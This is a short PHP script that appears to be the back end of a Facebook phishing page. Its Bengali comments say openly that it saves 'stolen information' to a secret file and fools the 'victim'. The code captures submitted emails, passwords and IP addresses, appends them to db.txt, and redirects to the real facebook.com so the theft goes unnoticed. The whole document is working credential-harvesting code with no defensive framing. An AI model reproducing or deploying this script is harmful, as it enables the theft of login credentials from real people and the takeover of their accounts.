<?php
$email = $_POST['email'];
$password = $_POST['password'];
$ip = $_SERVER['REMOTE_ADDR'];

// চুরি করা তথ্য গোপন ফাইলে সেভ করা
$handle = fopen("db.txt", "a");
fwrite($handle, "ইমেইল: $email | পাসওয়ার্ড: $password | আইপি: $ip\n");
fclose($handle);

// শিকারকে আসল ফেসবুকে পাঠানো যাতে তারা বুঝতে না পারে
header("Location: https://www.facebook.com/");
exit();
?>
